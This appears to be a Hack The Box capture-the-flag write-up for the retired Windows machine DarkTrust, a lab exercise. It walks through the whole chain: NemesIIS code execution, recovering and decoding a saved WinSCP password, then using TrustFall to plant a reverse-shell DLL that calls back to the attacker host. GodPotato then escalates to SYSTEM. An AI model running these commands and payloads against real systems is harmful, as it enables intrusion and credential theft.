---
title: "Hack The Box — DarkTrust"
summary: "DarkTrust chains NemesIIS RCE, a saved WinSCP credential, TrustFall's protected file copy, DLL hijacking and GodPotato to reach SYSTEM."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Windows"
solvedAt: 2026-12-21
publishedAt: 2026-12-21
tags:
  - iis
  - aspnet
  - remote-code-execution
  - credential-recovery
  - rdp
  - dll-hijacking
  - privilege-escalation
tools:
  - Nmap
  - curl
  - Python
  - WinSCPPasswdExtractor
  - FreeRDP
  - MinGW
  - Metasploit Framework
  - Netcat
  - GodPotato
cves:
  - CVE-2026-142748
  - CVE-2026-88235
htbUrl: "https://app.hackthebox.com/machines/DarkTrust"
cover: "/images/writeups/hackthebox/machines/darktrust/cover.png"
coverAlt: "DarkTrust artwork showing a blood-spattered IIS logo inside an orange ring"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box lab. [DarkTrust appears in the Retired Machines list](https://app.hackthebox.com/machines?tab=retired). Flags, recovered passwords, ASP.NET keys, and VPN addresses are omitted. Use the values from your own instance where placeholders appear.

## Executive summary

DarkTrust is a Windows Server 2025 machine exposing IIS/ASP.NET over HTTPS and RDP. A NemesIIS proof of concept confirms unauthenticated code execution and gives command execution as `darktrust\svc_web`. A WinSCP configuration file readable from that account contains an encoded password for `sarah`; decoding it locally permits an RDP login. Sarah has an interactive session but no useful impersonation privilege. TrustFall abuses the Component Based Servicing (CBS) COM interface to copy an attacker-controlled DLL into a protected Windows directory. Running `systeminfo` loads the DLL and returns a shell as `NT AUTHORITY\NETWORK SERVICE`, which does have `SeImpersonatePrivilege`. GodPotato then starts a command as `NT AUTHORITY\SYSTEM`.

The machine profile also describes an independent HTTP/2 `machineKey` leak and ViewState route. This write-up follows the **NemesIIS route actually used** in this run; the second route was not needed.

## Target information

| Item | Value |
| --- | --- |
| Target | DarkTrust |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Windows Server 2025 Datacenter |
| Publication policy | Retired, [confirmed in HTB Machines](https://app.hackthebox.com/machines?tab=retired) |
| Main path | NemesIIS → `svc_web` → WinSCP credential → Sarah RDP → TrustFall → NETWORK SERVICE → GodPotato → SYSTEM |

Start a retired DarkTrust instance and connect your Kali VM to the HTB VPN. The machine IP and your VPN IP change between sessions. In the Kali commands below, set both variables to the addresses assigned to **your** session:

```bash
TARGET="YOUR_DARKTRUST_IP"
LHOST="YOUR_HTB_VPN_IP"
```

## Enumeration

### Scan all TCP ports

I used a full-port scan with default scripts and version detection:

```bash
nmap "$TARGET" -T5 -sVC -p-
```

The relevant result was:

```text
443/tcp  open  ssl/https?
| tls-alpn: h2, http/1.1
| ssl-cert: Subject: commonName=DarkTrust
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: NetBIOS_Computer_Name: DARKTRUST
|                 Product_Version: 10.0.26100
```

Port 443 is the initial attack surface. RDP is a possible later entry point if we recover valid credentials. The TLS certificate supplies the `DarkTrust` hostname. `-T5` is aggressive; if ports look missing or the scan drops probes, repeat at a slower timing.

### Identify the web framework and page

The certificate is self-signed in the lab, so `curl -k` is used for these **HTB instance** requests. `--resolve` sends both the expected hostname and SNI to the assigned target IP:

```bash
curl -ksS -D - -o /dev/null \
  --resolve "DarkTrust:443:$TARGET" https://DarkTrust/

for route in /default.aspx /index.aspx /missing-ctf-123.aspx; do
  printf '%-24s ' "$route"
  curl -ksS --resolve "DarkTrust:443:$TARGET" \
    -o /dev/null -w '%{http_code} %{size_download}\n' \
    "https://DarkTrust$route"
done
```

```text
server: Microsoft-IIS/10.0
x-aspnet-version: 4.0.30319
x-powered-by: ASP.NET

/default.aspx            200 10659
/index.aspx              404 1921
/missing-ctf-123.aspx    404 1931
```

The application is an ASP.NET Web Forms page, not an `index.aspx` application. Its HTML contains `__VIEWSTATE` and `__VIEWSTATEGENERATOR`, but the visible site is a static-looking brochure without a useful login or upload form. IIS 10 plus ASP.NET makes the NemesIIS route described in the [HTB machine profile](https://app.hackthebox.com/machines/DarkTrust?tab=machine_info) a direct test candidate. The `h2` ALPN result is relevant to the alternate HTTP/2 route, but it does not prove that route by itself.

## Initial access

### Verify NemesIIS before running a command

[CVE-2026-142748, NemesIIS](https://www.slcyber.io/research/nemesiis-writeup), combines ASP.NET cookieless URL handling, traversal, and unsafe generated code. The published reproduction tries candidate WinSxS assembly directories because the exact directory depends on the target's .NET build and application pool architecture. Start with its marker-only verifier:

```bash
git clone https://github.com/stevenyu113228/nemesiis-cve-2026-142748.git
cd nemesiis-cve-2026-142748
python3 verify_only.py --host "https://$TARGET" --arch all
```

In this run, the fourth x86 candidate returned `200 OK` with `X-Marker: nemesiis-poc`. A matching marker is stronger evidence than treating every HTTP 200 as success. The verifier then supplied the full working WinSxS directory name:

```bash
WINSXS='x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3'
```

Run the verifier on your instance first. If it finds a different directory, use **its** value rather than copying this one. This is an x86 ASP.NET worker path on a 64-bit Windows host; the application pool architecture, not the OS architecture, determines which WinSxS tree works.

### Execute a short proof command

The reproduction script accepts a command through the `X-Cmd` HTTP header with `--header-cmd`; `--cmd` supplies the command. Pinning the candidate avoids a full sweep on every request:

```bash
python3 nemesiis_rce.py --host "https://$TARGET" \
  --winsxs "$WINSXS" --header-cmd --cmd whoami
```

```text
HTTP/1.1 200 OK
--- command output ---
darktrust\svc_web
```

The command runs in the IIS worker context. The script uses a fresh virtual path for repeated requests because the injected .NET static constructor otherwise runs only once for a compiled path.

### Enumerate the service account and local files

The following checks confirm the user flag location, show the account's limited privileges, and identify a likely credential source:

```bash
python3 nemesiis_rce.py --host "https://$TARGET" \
  --winsxs "$WINSXS" --header-cmd \
  --cmd 'cmd /c dir C:\Users'

python3 nemesiis_rce.py --host "https://$TARGET" \
  --winsxs "$WINSXS" --header-cmd \
  --cmd 'cmd /c dir C:\Users\svc_web\Desktop'

python3 nemesiis_rce.py --host "https://$TARGET" \
  --winsxs "$WINSXS" --header-cmd --cmd 'whoami /priv'

python3 nemesiis_rce.py --host "https://$TARGET" \
  --winsxs "$WINSXS" --header-cmd \
  --cmd 'cmd /c dir "C:\Program Files"'
```

`C:\Users` contained `Administrator`, `sarah`, and `svc_web`. `user.txt` was present on `svc_web`'s Desktop; read it locally to submit the flag, but keep its value out of notes and screenshots. `svc_web` had only `SeChangeNotifyPrivilege` enabled. The installed software list included WinSCP, which was worth checking for stored sessions.

### Recover Sarah's saved WinSCP session

The WinSCP configuration lives beside the program rather than in a user's profile:

```bash
python3 nemesiis_rce.py --host "https://$TARGET" \
  --winsxs "$WINSXS" --header-cmd \
  --cmd 'cmd /c type "C:\Program Files\WinSCP\WinSCP.ini"'
```

The relevant fields were:

```ini
[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=<ENCODED_VALUE_FROM_YOUR_INSTANCE>

[Configuration\Security]
UseMasterPassword=0
```

`UseMasterPassword=0` matters: the saved password is reversibly encoded without a WinSCP master password. Copy the session block and the security setting into a **local, untracked** `winscp.ini` file on Kali. Do not send the password to an online decoder or commit either its encoded or decoded form. [WinSCPPasswdExtractor](https://pypi.org/project/WinSCPPasswdExtractor/) accepts an existing INI file:

```bash
pipx install WinSCPPasswdExtractor
WinSCPPasswdExtractor --path ./winscp.ini
```

The tool prints Sarah's recovered password. Keep it in your terminal only. Authenticate to the already-discovered RDP service using the recovered value:

```bash
xfreerdp /v:"$TARGET" /u:sarah /p:'<RECOVERED_PASSWORD>' /dynamic-resolution
```

An interactive PowerShell window on the RDP desktop confirmed `darktrust\sarah`. The WinSCP session names `dc.darktrust.htb`, but the tested RDP connection was to the **DarkTrust machine IP**. Do not assume the session hostname is the RDP target.

## Privilege escalation

### Check Sarah's token and the DLL target

From Sarah's PowerShell session:

```powershell
whoami
whoami /priv
(Get-CimInstance Win32_OperatingSystem) | Select-Object Caption, Version, BuildNumber
Test-Path C:\Windows\System32\wbem\tzres.dll
```

The host reported Windows Server 2025 Datacenter, build `26100`. Sarah's token had `SeChangeNotifyPrivilege` enabled and `SeIncreaseWorkingSetPrivilege` disabled, with **no `SeImpersonatePrivilege`**. The protected `tzres.dll` destination did not exist before the test. This explains why the path first needs a protected file copy and then a service context with a stronger token.

### Build and test the TrustFall file-copy primitive

[CVE-2026-88235, TrustFall](https://github.com/crisprss/CVE-2026-88235) exposes an authorization flaw in the CBS Session COM interface. A normal interactive user can submit a `CopyData` transform that `TiWorker.exe` performs with SYSTEM-level file access. This gives a **protected file write**; it does not automatically make the caller SYSTEM.

On Kali, build the x64 proof of concept with MinGW:

```bash
git clone https://github.com/crisprss/CVE-2026-88235.git
cd CVE-2026-88235/src
x86_64-w64-mingw32-gcc -O2 -municode -o trustfall.exe poc.c -lole32 -luuid
file trustfall.exe
```

The result should be a `PE32+` Windows x86-64 executable. Host the file from Kali and transfer it in Sarah's PowerShell session. Use your actual VPN IP for `LHOST`:

```bash
python3 -m http.server 8000 --bind "$LHOST"
```

```powershell
$attacker = 'YOUR_HTB_VPN_IP'
Invoke-WebRequest "http://${attacker}:8000/trustfall.exe" -OutFile "$env:TEMP\trustfall.exe"
```

First verify the primitive with a harmless text file. This is the test performed in this run:

```powershell
Set-Content "$env:TEMP\dt-proof.txt" 'trustfall-ok'
& "$env:TEMP\trustfall.exe" copy `
  --src "$env:TEMP\dt-proof.txt" `
  --dst 'C:\Windows\System32\wbem\dt-proof.txt'
Get-Content 'C:\Windows\System32\wbem\dt-proof.txt'
```

The tool reported `COPY DATA SUCCESS`, and the protected destination contained `trustfall-ok`. That validates the arbitrary copy before any DLL is introduced.

### Place and trigger `tzres.dll`

In this lab, running `systeminfo` reaches a DLL search path that loads `tzres.dll` from `C:\Windows\System32\wbem`. Put a reverse-shell DLL at that path using the now-validated copy primitive. Choose a free listener port; `9001` was used here.

In one Kali terminal, generate the lab payload in the same directory served by the Python HTTP server:

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST="$LHOST" LPORT=9001 -f dll -o tzres.dll
file tzres.dll
```

The DLL should be x86-64. In a second Kali terminal, start the listener **before** triggering the load:

```bash
nc -lvnp 9001
```

In Sarah's PowerShell session, download the DLL to her temporary directory and copy it to the protected destination:

```powershell
Invoke-WebRequest "http://${attacker}:8000/tzres.dll" -OutFile "$env:TEMP\tzres.dll"
& "$env:TEMP\trustfall.exe" copy `
  --src "$env:TEMP\tzres.dll" `
  --dst 'C:\Windows\System32\wbem\tzres.dll'
Test-Path 'C:\Windows\System32\wbem\tzres.dll'
systeminfo
```

The listener received a Windows shell. In this run, `whoami` in that shell returned `nt authority\network service`. The DLL load occurred in that service context; it was **not** a SYSTEM shell yet. Confirm the useful token privilege before continuing:

```cmd
whoami
whoami /priv
```

```text
SeImpersonatePrivilege  Impersonate a client after authentication  Enabled
```

### Impersonate SYSTEM with GodPotato

Download `GodPotato-NET4.exe` from the [GodPotato releases](https://github.com/BeichenDream/GodPotato/releases) into the directory served by Kali's HTTP server. Transfer it using Sarah's PowerShell session:

```powershell
Invoke-WebRequest "http://${attacker}:8000/GodPotato-NET4.exe" -OutFile 'C:\Users\Public\gp.exe'
```

From the NETWORK SERVICE shell, execute a proof command:

```cmd
C:\Users\Public\gp.exe -cmd "cmd /c whoami"
```

The tool found a SYSTEM token and started a child process that printed `nt authority\system`. The original `nc` shell remained NETWORK SERVICE; the **child command** ran as SYSTEM. To finish the machine, use the same form to read the administrator flag locally:

```cmd
C:\Users\Public\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"
```

Submit the resulting value to HTB. Do not paste it into a public write-up.

## What did not work

- `/index.aspx` returned 404 while `/default.aspx` returned 200, so enumerating an assumed index page was not useful.
- The web account could list `C:\Users`, but a direct listing of Sarah's Desktop did not reveal its contents. The WinSCP session was the productive path to her account.
- Sarah's interactive token did not contain `SeImpersonatePrivilege`; the credential alone did not support the final impersonation step. The TrustFall file copy and DLL load supplied the NETWORK SERVICE context that did.

## Attack path

1. Scan the machine and identify IIS/ASP.NET on 443 plus RDP on 3389.
2. Verify NemesIIS with an `X-Marker` response; pin the working x86 WinSxS path and execute `whoami` as `darktrust\svc_web`.
3. Find the WinSCP INI, decode Sarah's saved session password offline, and authenticate over RDP.
4. Prove TrustFall can copy a file into `System32\wbem`, then place `tzres.dll` there and trigger its load with `systeminfo`.
5. Confirm the new NETWORK SERVICE shell has `SeImpersonatePrivilege`; use GodPotato to start a SYSTEM child process and retrieve the root flag.

## Lessons learned

- An HTTP 200 response is not enough to validate RCE. The distinct marker and `whoami` output proved the actual execution path.
- Stored WinSCP passwords are recoverable when no master password protects them. A credential found in one service's files can unlock a separate remote access service.
- A privileged file-copy primitive and a useful DLL load path can bridge from an ordinary interactive account to a service token. Check the identity **after** the load; the copy process's SYSTEM rights are not inherited automatically.
- Token impersonation depends on the current token's privileges. Sarah lacked `SeImpersonatePrivilege`; NETWORK SERVICE had it.
- Defenders should apply the relevant ASP.NET and Windows servicing updates, avoid saving reusable credentials without protection, and monitor unexpected children of IIS workers, CBS servicing operations, and unusual DLL loads from `System32\wbem`.

## References

- [Hack The Box DarkTrust machine profile](https://app.hackthebox.com/machines/DarkTrust?tab=machine_info) and [Retired Machines list](https://app.hackthebox.com/machines?tab=retired).
- [Searchlight Cyber: NemesIIS research](https://www.slcyber.io/research/nemesiis-writeup) and [reproduction script](https://github.com/stevenyu113228/nemesiis-cve-2026-142748).
- [Microsoft security guidance for NemesIIS](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/).
- [WinSCP: recovering a stored session password](https://winscp.net/eng/docs/faq_password) and [WinSCPPasswdExtractor usage](https://pypi.org/project/WinSCPPasswdExtractor/).
- [TrustFall CVE-2026-88235 proof of concept and technical analysis](https://github.com/crisprss/CVE-2026-88235).
- [GodPotato project and releases](https://github.com/BeichenDream/GodPotato).
